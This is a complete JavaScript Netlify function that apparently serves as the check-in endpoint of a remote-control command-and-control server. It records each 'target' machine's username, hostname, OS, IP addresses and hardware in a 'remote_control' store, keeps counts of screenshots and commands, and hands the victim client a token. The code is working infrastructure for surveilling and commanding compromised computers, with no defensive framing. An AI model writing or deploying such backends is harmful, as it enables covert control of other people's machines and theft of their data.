const { getStore } = require("@netlify/blobs");
const crypto = require('crypto');

exports.handler = async (event, context) => {
  const headers = {
    'Content-Type': 'application/json',
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Methods': 'POST, OPTIONS',
    'Access-Control-Allow-Headers': 'Content-Type'
  };

  if (event.httpMethod === 'OPTIONS') {
    return { statusCode: 200, headers, body: '' };
  }

  if (event.httpMethod !== 'POST') {
    return {
      statusCode: 405,
      headers,
      body: JSON.stringify({ error: 'Method not allowed' })
    };
  }

  try {
    const data = JSON.parse(event.body);
    
    if (!data.target_id) {
      return {
        statusCode: 400,
        headers,
        body: JSON.stringify({ error: 'Missing target_id' })
      };
    }

    const store = getStore('remote_control');
    const targetId = data.target_id;
    const now = Date.now();

    const targetInfo = {
      id: targetId,
      username: data.username || 'Unknown',
      hostname: data.hostname || 'Unknown',
      os: data.os || 'Unknown',
      os_version: data.os_version || '',
      architecture: data.architecture || 'Unknown',
      processor: data.processor || 'Unknown',
      ip: data.ip || 'Unknown',
      all_ips: data.all_ips || [],
      ram_gb: data.ram_gb || 0,
      cpu_cores: data.cpu_cores || 0,
      disk_gb: data.disk_gb || 0,
      version: data.version || '1.0',
      first_seen: now,
      last_seen: now,
      online: true,
      uptime: 0,
      screenshots_count: 0,
      commands_count: 0,
      token: crypto.randomBytes(32).toString('hex')
    };

    await store.set(`target:${targetId}`, JSON.stringify(targetInfo));

    let activeList = await store.get('active_targets');
    if (!activeList) {
      activeList = [];
    } else {
      activeList = JSON.parse(activeList);
    }

    if (!activeList.includes(targetId)) {
      activeList.push(targetId);
      await store.set('active_targets', JSON.stringify(activeList));
    }

    console.log(`[REGISTER] New target: ${targetId}`);

    return {
      statusCode: 200,
      headers,
      body: JSON.stringify({
        success: true,
        target_id: targetId,
        token: targetInfo.token,
        message: 'Registration successful'
      })
    };

  } catch (error) {
    console.error('Registration error:', error);
    
    return {
      statusCode: 500,
      headers,
      body: JSON.stringify({ 
        error: 'Internal server error',
        details: error.message 
      })
    };
  }
};